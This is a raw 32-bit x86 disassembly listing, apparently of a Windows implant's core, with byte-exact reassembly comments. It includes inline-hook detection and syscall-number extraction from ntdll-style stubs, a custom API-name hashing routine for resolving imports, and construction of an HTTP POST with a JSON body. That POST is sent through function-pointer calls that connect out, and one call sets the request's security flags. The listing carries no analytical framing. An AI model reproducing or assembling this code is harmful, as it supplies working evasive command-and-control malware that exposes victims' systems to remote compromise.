00000657: eb 0e                      jmp 0x667
00000659: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000660: 83 c0 01                   add eax, 1
00000663: 39 c2                      cmp edx, eax
00000665: 74 19                      je 0x680
00000667: 80 38 0f                   cmp byte ptr [eax], 0xf
0000066a: 75 f4                      jne 0x660
0000066c: 80 78 01 34                cmp byte ptr [eax + 1], 0x34
00000670: 75 ee                      jne 0x660
00000672: 80 78 02 c3                cmp byte ptr [eax + 2], 0xc3
00000676: 75 e8                      jne 0x660
00000678: c3                         ret
00000679: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000680: 31 c0                      xor eax, eax
00000682: c3                         ret
00000683: 90                         nop
00000684: 90                         nop
00000685: 90                         nop
00000686: 90                         nop
00000687: 90                         nop
00000688: 90                         nop
00000689: 90                         nop
0000068a: 90                         nop
0000068b: 90                         nop
0000068c: 90                         nop
0000068d: 90                         nop
0000068e: 90                         nop
0000068f: 90                         nop
00000690: 64 a1 c0 00 00 00          mov eax, dword ptr fs:[0xc0]
00000696: 85 c0                      test eax, eax
00000698: 0f 95 c0                   setne al
0000069b: 0f b6 c0                   movzx eax, al
0000069e: c3                         ret
0000069f: 90                         nop
000006a0: 55                         push ebp
000006a1: 57                         push edi
000006a2: 56                         push esi
000006a3: 53                         push ebx
000006a4: 81 ec d0 00 00 00          sub esp, 0xd0
000006aa: 8b bc 24 e4 00 00 00       mov edi, dword ptr [esp + 0xe4]
000006b1: 85 ff                      test edi, edi
000006b3: 0f 84 17 01 00 00          je 0x7d0
000006b9: 8b 84 24 e8 00 00 00       mov eax, dword ptr [esp + 0xe8]
000006c0: 85 c0                      test eax, eax
000006c2: 0f 84 08 01 00 00          je 0x7d0
000006c8: 89 f8                      mov eax, edi
000006ca: e8 81 1e 00 00             call 0x2550
000006cf: 89 c6                      mov esi, eax
000006d1: 8b 84 24 e8 00 00 00       mov eax, dword ptr [esp + 0xe8]
000006d8: e8 73 1e 00 00             call 0x2550
000006dd: 31 c9                      xor ecx, ecx
000006df: 89 c5                      mov ebp, eax
000006e1: 85 f6                      test esi, esi
000006e3: 7e 1e                      jle 0x703
000006e5: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
000006e8: 0f b6 04 0f                movzx eax, byte ptr [edi + ecx]
000006ec: 8d 58 bf                   lea ebx, [eax - 0x41]
000006ef: 8d 50 20                   lea edx, [eax + 0x20]
000006f2: 80 fb 1a                   cmp bl, 0x1a
000006f5: 0f 42 c2                   cmovb eax, edx
000006f8: 88 44 0c 08                mov byte ptr [esp + ecx + 8], al
000006fc: 83 c1 01                   add ecx, 1
000006ff: 39 ce                      cmp esi, ecx
00000701: 75 e5                      jne 0x6e8
00000703: 8b bc 24 e8 00 00 00       mov edi, dword ptr [esp + 0xe8]
0000070a: 31 d2                      xor edx, edx
0000070c: 85 ed                      test ebp, ebp
0000070e: 7e 1b                      jle 0x72b
00000710: 0f b6 04 17                movzx eax, byte ptr [edi + edx]
00000714: 8d 58 bf                   lea ebx, [eax - 0x41]
00000717: 8d 48 20                   lea ecx, [eax + 0x20]
0000071a: 80 fb 1a                   cmp bl, 0x1a
0000071d: 0f 42 c1                   cmovb eax, ecx
00000720: 88 44 14 6c                mov byte ptr [esp + edx + 0x6c], al
00000724: 83 c2 01                   add edx, 1
00000727: 39 d5                      cmp ebp, edx
00000729: 75 e5                      jne 0x710
0000072b: c6 44 34 08 00             mov byte ptr [esp + esi + 8], 0
00000730: 31 c0                      xor eax, eax
00000732: c6 44 2c 6c 00             mov byte ptr [esp + ebp + 0x6c], 0
00000737: eb 12                      jmp 0x74b
00000739: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000740: 83 c0 01                   add eax, 1
00000743: 38 ca                      cmp dl, cl
00000745: 0f 85 95 00 00 00          jne 0x7e0
0000074b: 0f b6 54 04 08             movzx edx, byte ptr [esp + eax + 8]
00000750: 0f b6 4c 04 6c             movzx ecx, byte ptr [esp + eax + 0x6c]
00000755: 84 d2                      test dl, dl
00000757: 75 e7                      jne 0x740
00000759: 0f b6 d1                   movzx edx, cl
0000075c: f7 da                      neg edx
0000075e: b8 01 00 00 00             mov eax, 1
00000763: 85 d2                      test edx, edx
00000765: 74 57                      je 0x7be
00000767: 0f b6 74 24 6c             movzx esi, byte ptr [esp + 0x6c]
0000076c: 89 f3                      mov ebx, esi
0000076e: 84 db                      test bl, bl
00000770: 74 4c                      je 0x7be
00000772: 0f b6 5c 24 08             movzx ebx, byte ptr [esp + 8]
00000777: 84 db                      test bl, bl
00000779: 74 43                      je 0x7be
0000077b: 89 f2                      mov edx, esi
0000077d: 89 d8                      mov eax, ebx
0000077f: 8d 4c 24 08                lea ecx, [esp + 8]
00000783: 89 de                      mov esi, ebx
00000785: 89 d3                      mov ebx, edx
00000787: eb 12                      jmp 0x79b
00000789: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000790: 0f b6 41 01                movzx eax, byte ptr [ecx + 1]
00000794: 83 c1 01                   add ecx, 1
00000797: 84 c0                      test al, al
00000799: 74 55                      je 0x7f0
0000079b: 38 c3                      cmp bl, al
0000079d: 75 f1                      jne 0x790
0000079f: 89 da                      mov edx, ebx
000007a1: 31 c0                      xor eax, eax
000007a3: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
000007a7: 90                         nop
000007a8: 3a 14 01                   cmp dl, byte ptr [ecx + eax]
000007ab: 75 e3                      jne 0x790
000007ad: 83 c0 01                   add eax, 1
000007b0: 0f b6 54 04 6c             movzx edx, byte ptr [esp + eax + 0x6c]
000007b5: 84 d2                      test dl, dl
000007b7: 75 ef                      jne 0x7a8
000007b9: b8 01 00 00 00             mov eax, 1
000007be: 81 c4 d0 00 00 00          add esp, 0xd0
000007c4: 5b                         pop ebx
000007c5: 5e                         pop esi
000007c6: 5f                         pop edi
000007c7: 5d                         pop ebp
000007c8: c3                         ret
000007c9: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
000007d0: 81 c4 d0 00 00 00          add esp, 0xd0
000007d6: 31 c0                      xor eax, eax
000007d8: 5b                         pop ebx
000007d9: 5e                         pop esi
000007da: 5f                         pop edi
000007db: 5d                         pop ebp
000007dc: c3                         ret
000007dd: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
000007e0: 29 ca                      sub edx, ecx
000007e2: e9 77 ff ff ff             jmp 0x75e   ; GAS-encoding override (exact bytes)
000007e7: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
000007ee: 66 90                      nop   ; GAS-encoding override (exact bytes)
000007f0: 89 d8                      mov eax, ebx
000007f2: 89 f3                      mov ebx, esi
000007f4: 89 c6                      mov esi, eax
000007f6: 8d 44 24 6c                lea eax, [esp + 0x6c]
000007fa: 89 f2                      mov edx, esi
000007fc: eb 0d                      jmp 0x80b
000007fe: 66 90                      nop   ; GAS-encoding override (exact bytes)
00000800: 0f b6 50 01                movzx edx, byte ptr [eax + 1]
00000804: 83 c0 01                   add eax, 1
00000807: 84 d2                      test dl, dl
00000809: 74 c5                      je 0x7d0
0000080b: 38 d3                      cmp bl, dl
0000080d: 75 f1                      jne 0x800
0000080f: 89 d9                      mov ecx, ebx
00000811: 31 d2                      xor edx, edx
00000813: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000817: 90                         nop
00000818: 38 0c 10                   cmp byte ptr [eax + edx], cl
0000081b: 75 e3                      jne 0x800
0000081d: 83 c2 01                   add edx, 1
00000820: 0f b6 4c 14 08             movzx ecx, byte ptr [esp + edx + 8]
00000825: 84 c9                      test cl, cl
00000827: 75 ef                      jne 0x818
00000829: eb 8e                      jmp 0x7b9
0000082b: 90                         nop
0000082c: 90                         nop
0000082d: 90                         nop
0000082e: 90                         nop
0000082f: 90                         nop
00000830: 53                         push ebx
00000831: 8b 44 24 08                mov eax, dword ptr [esp + 8]
00000835: 8b 4c 24 0c                mov ecx, dword ptr [esp + 0xc]
00000839: 80 78 ff cc                cmp byte ptr [eax - 1], 0xcc
0000083d: 74 3e                      je 0x87d
0000083f: 8b 54 24 10                mov edx, dword ptr [esp + 0x10]
00000843: 85 d2                      test edx, edx
00000845: 74 19                      je 0x860
00000847: 80 78 03 e9                cmp byte ptr [eax + 3], 0xe9
0000084b: 0f b6 18                   movzx ebx, byte ptr [eax]
0000084e: 74 05                      je 0x855
00000850: 80 fb e9                   cmp bl, 0xe9
00000853: 75 33                      jne 0x888
00000855: 83 c1 01                   add ecx, 1
00000858: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
0000085f: 90                         nop
00000860: 89 c2                      mov edx, eax
00000862: 83 e8 20                   sub eax, 0x20
00000865: 80 78 03 e9                cmp byte ptr [eax + 3], 0xe9
00000869: 0f b6 5a e0                movzx ebx, byte ptr [edx - 0x20]
0000086d: 74 05                      je 0x874
0000086f: 80 fb e9                   cmp bl, 0xe9
00000872: 75 14                      jne 0x888
00000874: 83 c1 01                   add ecx, 1
00000877: 80 7a df cc                cmp byte ptr [edx - 0x21], 0xcc
0000087b: 75 e3                      jne 0x860
0000087d: 31 d2                      xor edx, edx
0000087f: 89 d0                      mov eax, edx
00000881: 5b                         pop ebx
00000882: c3                         ret
00000883: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000887: 90                         nop
00000888: 31 d2                      xor edx, edx
0000088a: 80 fb b8                   cmp bl, 0xb8
0000088d: 75 f0                      jne 0x87f
0000088f: 80 78 05 e8                cmp byte ptr [eax + 5], 0xe8
00000893: 75 ea                      jne 0x87f
00000895: 80 78 06 03                cmp byte ptr [eax + 6], 3
00000899: 75 e4                      jne 0x87f
0000089b: 80 78 0d 8b                cmp byte ptr [eax + 0xd], 0x8b
0000089f: 75 de                      jne 0x87f
000008a1: 80 78 0e d4                cmp byte ptr [eax + 0xe], 0xd4
000008a5: 75 d8                      jne 0x87f
000008a7: 0f b6 50 02                movzx edx, byte ptr [eax + 2]
000008ab: 89 d3                      mov ebx, edx
000008ad: 0f b6 50 01                movzx edx, byte ptr [eax + 1]
000008b1: c1 e3 08                   shl ebx, 8
000008b4: 09 da                      or edx, ebx
000008b6: 01 ca                      add edx, ecx
000008b8: eb c5                      jmp 0x87f
000008ba: 90                         nop
000008bb: 90                         nop
000008bc: 90                         nop
000008bd: 90                         nop
000008be: 90                         nop
000008bf: 90                         nop
; --- custom 32-bit API-name hash (case-sensitive export name) ---
000008c0: 53                         push ebx
000008c1: 8b 5c 24 08                mov ebx, dword ptr [esp + 8]
000008c5: 0f be 13                   movsx edx, byte ptr [ebx]
000008c8: 84 d2                      test dl, dl
000008ca: 74 44                      je 0x910
000008cc: b9 10 00 00 00             mov ecx, 0x10
000008d1: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
000008d8: 8d 04 0a                   lea eax, [edx + ecx]
000008db: 83 c3 01                   add ebx, 1
000008de: 89 c2                      mov edx, eax
000008e0: c1 ea 08                   shr edx, 8
000008e3: 01 d0                      add eax, edx
000008e5: 0f be 13                   movsx edx, byte ptr [ebx]
000008e8: 89 c1                      mov ecx, eax
000008ea: c1 e1 07                   shl ecx, 7
000008ed: 31 c1                      xor ecx, eax
000008ef: 84 d2                      test dl, dl
000008f1: 75 e5                      jne 0x8d8
000008f3: 89 c8                      mov eax, ecx
000008f5: 5b                         pop ebx
000008f6: 83 f0 09                   xor eax, 9
000008f9: 01 c1                      add ecx, eax
000008fb: 89 c8                      mov eax, ecx
000008fd: c1 e0 0d                   shl eax, 0xd
00000900: 31 c8                      xor eax, ecx
00000902: 89 c1                      mov ecx, eax
00000904: c1 e9 13                   shr ecx, 0x13
00000907: 01 c8                      add eax, ecx
00000909: c3                         ret
0000090a: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000910: b8 29 20 05 00             mov eax, 0x52029
00000915: 5b                         pop ebx
00000916: c3                         ret
00000917: 90                         nop
00000918: 90                         nop
00000919: 90                         nop
0000091a: 90                         nop
0000091b: 90                         nop
0000091c: 90                         nop
0000091d: 90                         nop
0000091e: 90                         nop
0000091f: 90                         nop
00000920: 56                         push esi
00000921: 53                         push ebx
00000922: 8b 5c 24 0c                mov ebx, dword ptr [esp + 0xc]
00000926: 85 db                      test ebx, ebx
00000928: 74 56                      je 0x980
0000092a: 89 d8                      mov eax, ebx
0000092c: e8 cf 1c 00 00             call 0x2600
00000931: 8d 34 00                   lea esi, [eax + eax]
00000934: 01 de                      add esi, ebx
00000936: b9 10 00 00 00             mov ecx, 0x10
0000093b: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
0000093f: 90                         nop
00000940: 0f b6 03                   movzx eax, byte ptr [ebx]
00000943: 3c 60                      cmp al, 0x60
00000945: 8d 50 e0                   lea edx, [eax - 0x20]
00000948: 0f 47 c2                   cmova eax, edx
0000094b: 83 c3 01                   add ebx, 1
0000094e: 0f b6 d0                   movzx edx, al
00000951: 8d 04 0a                   lea eax, [edx + ecx]
00000954: 89 c2                      mov edx, eax
00000956: c1 ea 08                   shr edx, 8
00000959: 01 d0                      add eax, edx
0000095b: 89 c1                      mov ecx, eax
0000095d: c1 e1 07                   shl ecx, 7
00000960: 31 c1                      xor ecx, eax
00000962: 39 f3                      cmp ebx, esi
00000964: 75 da                      jne 0x940
00000966: 89 c8                      mov eax, ecx
00000968: 5b                         pop ebx
00000969: 5e                         pop esi
0000096a: 83 f0 09                   xor eax, 9
0000096d: 01 c8                      add eax, ecx
0000096f: 89 c1                      mov ecx, eax
00000971: c1 e1 0d                   shl ecx, 0xd
00000974: 31 c8                      xor eax, ecx
00000976: 89 c1                      mov ecx, eax
00000978: c1 e9 13                   shr ecx, 0x13
0000097b: 01 c8                      add eax, ecx
0000097d: c3                         ret
0000097e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00000980: 31 f6                      xor esi, esi
00000982: eb b0                      jmp 0x934
00000984: 90                         nop
00000985: 90                         nop
00000986: 90                         nop
00000987: 90                         nop
00000988: 90                         nop
00000989: 90                         nop
0000098a: 90                         nop
0000098b: 90                         nop
0000098c: 90                         nop
0000098d: 90                         nop
0000098e: 90                         nop
0000098f: 90                         nop
00000990: 56                         push esi
00000991: 53                         push ebx
00000992: 8b 54 24 10                mov edx, dword ptr [esp + 0x10]
00000996: 0f b6 44 24 0c             movzx eax, byte ptr [esp + 0xc]
0000099b: 0f be da                   movsx ebx, dl
0000099e: 89 d9                      mov ecx, ebx
000009a0: 89 c6                      mov esi, eax
000009a2: f7 d9                      neg ecx
000009a4: d3 e6                      shl esi, cl
000009a6: 89 d9                      mov ecx, ebx
000009a8: 5b                         pop ebx
000009a9: d3 f8                      sar eax, cl
000009ab: 84 d2                      test dl, dl
000009ad: 0f 4e c6                   cmovle eax, esi
000009b0: 5e                         pop esi
000009b1: c3                         ret
000009b2: 90                         nop
000009b3: 90                         nop
000009b4: 90                         nop
000009b5: 90                         nop
000009b6: 90                         nop
000009b7: 90                         nop
000009b8: 90                         nop
000009b9: 90                         nop
000009ba: 90                         nop
000009bb: 90                         nop
000009bc: 90                         nop
000009bd: 90                         nop
000009be: 90                         nop
000009bf: 90                         nop
000009c0: 55                         push ebp
000009c1: b9 22 7d 00 00             mov ecx, 0x7d22
000009c6: 57                         push edi
000009c7: 56                         push esi
000009c8: 53                         push ebx
000009c9: 83 ec 7c                   sub esp, 0x7c
000009cc: 8d 54 24 63                lea edx, [esp + 0x63]
000009d0: 8b 9c 24 90 00 00 00       mov ebx, dword ptr [esp + 0x90]
000009d7: 66 89 4c 24 41             mov word ptr [esp + 0x41], cx
000009dc: 8d 6c 24 41                lea ebp, [esp + 0x41]
000009e0: 89 14 24                   mov dword ptr [esp], edx
000009e3: c7 44 24 57 50 4f 53 54    mov dword ptr [esp + 0x57], 0x54534f50   ; literal "POST"
000009eb: c6 44 24 5b 00             mov byte ptr [esp + 0x5b], 0
000009f0: c7 44 24 63 7b 22 33 22    mov dword ptr [esp + 0x63], 0x2233227b   ; literal "{"3""
000009f8: c7 44 24 67 3a 30 2c 22    mov dword ptr [esp + 0x67], 0x222c303a   ; literal ":0,""
00000a00: c7 44 24 6b 30 22 3a 22    mov dword ptr [esp + 0x6b], 0x223a2230   ; literal "0":""
00000a08: c6 44 24 6f 00             mov byte ptr [esp + 0x6f], 0
00000a0d: c6 44 24 43 00             mov byte ptr [esp + 0x43], 0
00000a12: c7 44 24 44 00 00 00 00    mov dword ptr [esp + 0x44], 0
00000a1a: c7 44 24 48 00 00 00 00    mov dword ptr [esp + 0x48], 0
00000a22: c7 44 24 4c 00 11 00 00    mov dword ptr [esp + 0x4c], 0x1100
00000a2a: e8 01 1b 00 00             call 0x2530
00000a2f: 89 c6                      mov esi, eax
00000a31: 8b 43 60                   mov eax, dword ptr [ebx + 0x60]
00000a34: 89 04 24                   mov dword ptr [esp], eax
00000a37: e8 f4 1a 00 00             call 0x2530
00000a3c: 89 2c 24                   mov dword ptr [esp], ebp
00000a3f: 01 c6                      add esi, eax
00000a41: e8 ea 1a 00 00             call 0x2530
00000a46: 01 c6                      add esi, eax
00000a48: 8d 7e 01                   lea edi, [esi + 1]
00000a4b: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00000a51: 89 7c 24 08                mov dword ptr [esp + 8], edi
00000a55: c7 44 24 04 08 00 00 00    mov dword ptr [esp + 4], 8
00000a5d: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00000a60: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00000a63: 89 04 24                   mov dword ptr [esp], eax
00000a66: ff 93 90 00 00 00          call dword ptr [ebx + 0x90]
00000a6c: 83 ec 0c                   sub esp, 0xc
00000a6f: 8d 54 24 63                lea edx, [esp + 0x63]
00000a73: 89 04 24                   mov dword ptr [esp], eax
00000a76: 89 54 24 04                mov dword ptr [esp + 4], edx
00000a7a: 89 44 24 28                mov dword ptr [esp + 0x28], eax
00000a7e: e8 0d 1a 00 00             call 0x2490
00000a83: 8b 43 60                   mov eax, dword ptr [ebx + 0x60]
00000a86: 89 44 24 04                mov dword ptr [esp + 4], eax
00000a8a: 8b 44 24 28                mov eax, dword ptr [esp + 0x28]
00000a8e: 89 04 24                   mov dword ptr [esp], eax
00000a91: e8 fa 19 00 00             call 0x2490
00000a96: 89 6c 24 04                mov dword ptr [esp + 4], ebp
00000a9a: 8b 6c 24 28                mov ebp, dword ptr [esp + 0x28]
00000a9e: 89 2c 24                   mov dword ptr [esp], ebp
00000aa1: e8 ea 19 00 00             call 0x2490
00000aa6: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00000aac: 89 7c 24 08                mov dword ptr [esp + 8], edi
00000ab0: c7 44 24 04 08 00 00 00    mov dword ptr [esp + 4], 8
00000ab8: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00000abb: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00000abe: 89 04 24                   mov dword ptr [esp], eax
00000ac1: ff 93 90 00 00 00          call dword ptr [ebx + 0x90]
00000ac7: 83 ec 0c                   sub esp, 0xc
00000aca: 89 c1                      mov ecx, eax
00000acc: 89 44 24 2c                mov dword ptr [esp + 0x2c], eax
00000ad0: c7 44 24 10 08 00 00 00    mov dword ptr [esp + 0x10], 8
00000ad8: 8b 43 68                   mov eax, dword ptr [ebx + 0x68]
00000adb: 89 74 24 08                mov dword ptr [esp + 8], esi
00000adf: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
00000ae3: 89 4c 24 04                mov dword ptr [esp + 4], ecx
00000ae7: 89 2c 24                   mov dword ptr [esp], ebp
00000aea: e8 51 f5 ff ff             call 0x40
00000aef: 8b 43 5c                   mov eax, dword ptr [ebx + 0x5c]
00000af2: 85 c0                      test eax, eax
00000af4: 0f 84 ee 05 00 00          je 0x10e8
00000afa: 83 f8 01                   cmp eax, 1
00000afd: 0f 84 85 06 00 00          je 0x1188
00000b03: 83 f8 02                   cmp eax, 2
00000b06: 0f 84 04 06 00 00          je 0x1110
00000b0c: 8b 44 24 48                mov eax, dword ptr [esp + 0x48]
00000b10: 89 04 24                   mov dword ptr [esp], eax
00000b13: e8 18 1a 00 00             call 0x2530
00000b18: 89 c6                      mov esi, eax
00000b1a: 8b 43 3c                   mov eax, dword ptr [ebx + 0x3c]
00000b1d: 89 04 24                   mov dword ptr [esp], eax
00000b20: e8 0b 1a 00 00             call 0x2530
00000b25: 01 c6                      add esi, eax
00000b27: 8b 43 40                   mov eax, dword ptr [ebx + 0x40]
00000b2a: 89 04 24                   mov dword ptr [esp], eax
00000b2d: e8 fe 19 00 00             call 0x2530
00000b32: 89 c2                      mov edx, eax
00000b34: 8d 54 16 01                lea edx, [esi + edx + 1]
00000b38: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00000b3e: 89 54 24 08                mov dword ptr [esp + 8], edx
00000b42: c7 44 24 04 08 00 00 00    mov dword ptr [esp + 4], 8
00000b4a: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00000b4d: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00000b50: 89 04 24                   mov dword ptr [esp], eax
00000b53: ff 93 90 00 00 00          call dword ptr [ebx + 0x90]
00000b59: 83 ec 0c                   sub esp, 0xc
00000b5c: 89 c7                      mov edi, eax
00000b5e: 89 44 24 30                mov dword ptr [esp + 0x30], eax
00000b62: 8b 43 3c                   mov eax, dword ptr [ebx + 0x3c]
00000b65: 89 3c 24                   mov dword ptr [esp], edi
00000b68: 89 44 24 04                mov dword ptr [esp + 4], eax
00000b6c: e8 1f 19 00 00             call 0x2490
00000b71: 8b 44 24 48                mov eax, dword ptr [esp + 0x48]
00000b75: 89 3c 24                   mov dword ptr [esp], edi
00000b78: 89 44 24 04                mov dword ptr [esp + 4], eax
00000b7c: e8 0f 19 00 00             call 0x2490
00000b81: 8b 43 40                   mov eax, dword ptr [ebx + 0x40]
00000b84: 89 3c 24                   mov dword ptr [esp], edi
00000b87: 89 44 24 04                mov dword ptr [esp + 4], eax
00000b8b: e8 00 19 00 00             call 0x2490
00000b90: 8b 53 30                   mov edx, dword ptr [ebx + 0x30]
00000b93: 83 fa 01                   cmp edx, 1
00000b96: 19 c0                      sbb eax, eax
00000b98: f7 d0                      not eax
00000b9a: 83 e0 03                   and eax, 3
00000b9d: 83 7b 58 01                cmp dword ptr [ebx + 0x58], 1
00000ba1: c7 44 24 10 00 00 00 00    mov dword ptr [esp + 0x10], 0
00000ba9: c7 44 24 0c 00 00 00 00    mov dword ptr [esp + 0xc], 0
00000bb1: 19 f6                      sbb esi, esi
00000bb3: 89 54 24 08                mov dword ptr [esp + 8], edx
00000bb7: 81 e6 00 00 80 ff          and esi, 0xff800000
00000bbd: 89 44 24 04                mov dword ptr [esp + 4], eax
00000bc1: 8b 43 64                   mov eax, dword ptr [ebx + 0x64]
00000bc4: 81 ee 00 fd 37 7b          sub esi, 0x7b37fd00
00000bca: 89 04 24                   mov dword ptr [esp], eax
00000bcd: ff 93 e8 00 00 00          call dword ptr [ebx + 0xe8]
00000bd3: 83 ec 14                   sub esp, 0x14
00000bd6: 89 c1                      mov ecx, eax
00000bd8: 89 44 24 34                mov dword ptr [esp + 0x34], eax
00000bdc: 85 c0                      test eax, eax
00000bde: 0f 84 58 04 00 00          je 0x103c
00000be4: c7 44 24 1c 00 00 00 00    mov dword ptr [esp + 0x1c], 0
00000bec: c7 44 24 18 00 00 00 00    mov dword ptr [esp + 0x18], 0
00000bf4: c7 44 24 14 03 00 00 00    mov dword ptr [esp + 0x14], 3
00000bfc: c7 44 24 10 00 00 00 00    mov dword ptr [esp + 0x10], 0
00000c04: c7 44 24 0c 00 00 00 00    mov dword ptr [esp + 0xc], 0
00000c0c: 0f b7 43 54                movzx eax, word ptr [ebx + 0x54]
00000c10: 89 44 24 08                mov dword ptr [esp + 8], eax
00000c14: 8b 03                      mov eax, dword ptr [ebx]
00000c16: 89 0c 24                   mov dword ptr [esp], ecx
00000c19: 89 44 24 04                mov dword ptr [esp + 4], eax
00000c1d: ff 93 ec 00 00 00          call dword ptr [ebx + 0xec]
00000c23: 83 ec 20                   sub esp, 0x20
00000c26: 89 c1                      mov ecx, eax
00000c28: 89 44 24 38                mov dword ptr [esp + 0x38], eax
00000c2c: 85 c0                      test eax, eax
00000c2e: 0f 84 f8 03 00 00          je 0x102c
00000c34: c7 44 24 1c 00 00 00 00    mov dword ptr [esp + 0x1c], 0
00000c3c: 89 74 24 18                mov dword ptr [esp + 0x18], esi
00000c40: c7 44 24 14 00 00 00 00    mov dword ptr [esp + 0x14], 0
00000c48: c7 44 24 10 00 00 00 00    mov dword ptr [esp + 0x10], 0
00000c50: c7 44 24 0c 00 00 00 00    mov dword ptr [esp + 0xc], 0
00000c58: 8b 43 04                   mov eax, dword ptr [ebx + 4]
00000c5b: 89 0c 24                   mov dword ptr [esp], ecx
00000c5e: 89 44 24 08                mov dword ptr [esp + 8], eax
00000c62: 8d 44 24 57                lea eax, [esp + 0x57]
00000c66: 89 44 24 04                mov dword ptr [esp + 4], eax
00000c6a: ff 93 f0 00 00 00          call dword ptr [ebx + 0xf0]
00000c70: 83 ec 20                   sub esp, 0x20
00000c73: 89 c5                      mov ebp, eax
00000c75: 85 c0                      test eax, eax
00000c77: 0f 84 9f 03 00 00          je 0x101c
00000c7d: 8b 43 34                   mov eax, dword ptr [ebx + 0x34]
00000c80: 8b b3 f4 00 00 00          mov esi, dword ptr [ebx + 0xf4]
00000c86: 85 c0                      test eax, eax
00000c88: 74 62                      je 0xcec
00000c8a: 8b 53 38                   mov edx, dword ptr [ebx + 0x38]
00000c8d: 85 d2                      test edx, edx
00000c8f: 74 5b                      je 0xcec
00000c91: 89 04 24                   mov dword ptr [esp], eax
00000c94: e8 97 18 00 00             call 0x2530
00000c99: 83 c0 01                   add eax, 1
00000c9c: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
00000ca0: 8b 43 34                   mov eax, dword ptr [ebx + 0x34]
00000ca3: c7 44 24 04 2b 00 00 00    mov dword ptr [esp + 4], 0x2b
00000cab: 89 44 24 08                mov dword ptr [esp + 8], eax
00000caf: 89 2c 24                   mov dword ptr [esp], ebp
00000cb2: ff d6                      call esi
00000cb4: 8b 43 38                   mov eax, dword ptr [ebx + 0x38]
00000cb7: 8b b3 f4 00 00 00          mov esi, dword ptr [ebx + 0xf4]
00000cbd: 83 ec 10                   sub esp, 0x10
00000cc0: 89 04 24                   mov dword ptr [esp], eax
00000cc3: e8 68 18 00 00             call 0x2530
00000cc8: 83 c0 01                   add eax, 1
00000ccb: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
00000ccf: 8b 43 38                   mov eax, dword ptr [ebx + 0x38]
00000cd2: c7 44 24 04 2c 00 00 00    mov dword ptr [esp + 4], 0x2c
00000cda: 89 44 24 08                mov dword ptr [esp + 8], eax
00000cde: 89 2c 24                   mov dword ptr [esp], ebp
00000ce1: ff d6                      call esi
00000ce3: 8b b3 f4 00 00 00          mov esi, dword ptr [ebx + 0xf4]
00000ce9: 83 ec 10                   sub esp, 0x10
00000cec: 8d 44 24 4c                lea eax, [esp + 0x4c]
00000cf0: c7 44 24 0c 04 00 00 00    mov dword ptr [esp + 0xc], 4
00000cf8: 89 44 24 08                mov dword ptr [esp + 8], eax
00000cfc: c7 44 24 04 1f 00 00 00    mov dword ptr [esp + 4], 0x1f
00000d04: 89 2c 24                   mov dword ptr [esp], ebp
00000d07: ff d6                      call esi
00000d09: 8b 43 50                   mov eax, dword ptr [ebx + 0x50]
00000d0c: 31 f6                      xor esi, esi
00000d0e: 83 ec 10                   sub esp, 0x10
00000d11: 85 c0                      test eax, eax
00000d13: 7e 2f                      jle 0xd44
00000d15: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000d18: c7 44 24 0c 00 00 00 20    mov dword ptr [esp + 0xc], 0x20000000
00000d20: c7 44 24 08 ff ff ff ff    mov dword ptr [esp + 8], 0xffffffff
00000d28: 8b 44 b3 08                mov eax, dword ptr [ebx + esi*4 + 8]
00000d2c: 83 c6 01                   add esi, 1
00000d2f: 89 2c 24                   mov dword ptr [esp], ebp
00000d32: 89 44 24 04                mov dword ptr [esp + 4], eax
00000d36: ff 93 f8 00 00 00          call dword ptr [ebx + 0xf8]
00000d3c: 83 ec 10                   sub esp, 0x10
00000d3f: 39 73 50                   cmp dword ptr [ebx + 0x50], esi
00000d42: 7f d4                      jg 0xd18
00000d44: 8b 7c 24 30                mov edi, dword ptr [esp + 0x30]
00000d48: 8b b3 fc 00 00 00          mov esi, dword ptr [ebx + 0xfc]
00000d4e: 89 3c 24                   mov dword ptr [esp], edi
00000d51: e8 da 17 00 00             call 0x2530
00000d56: 89 7c 24 0c                mov dword ptr [esp + 0xc], edi
00000d5a: 89 44 24 10                mov dword ptr [esp + 0x10], eax
00000d5e: c7 44 24 08 00 00 00 00    mov dword ptr [esp + 8], 0
00000d66: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00000d6e: 89 2c 24                   mov dword ptr [esp], ebp
00000d71: ff d6                      call esi
00000d73: 83 ec 14                   sub esp, 0x14
00000d76: 85 c0                      test eax, eax
00000d78: 0f 84 92 02 00 00          je 0x1010
00000d7e: 31 f6                      xor esi, esi
00000d80: eb 7c                      jmp 0xdfe
00000d82: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000d88: 83 c0 01                   add eax, 1
00000d8b: 64 8b 0d 18 00 00 00       mov ecx, dword ptr fs:[0x18]
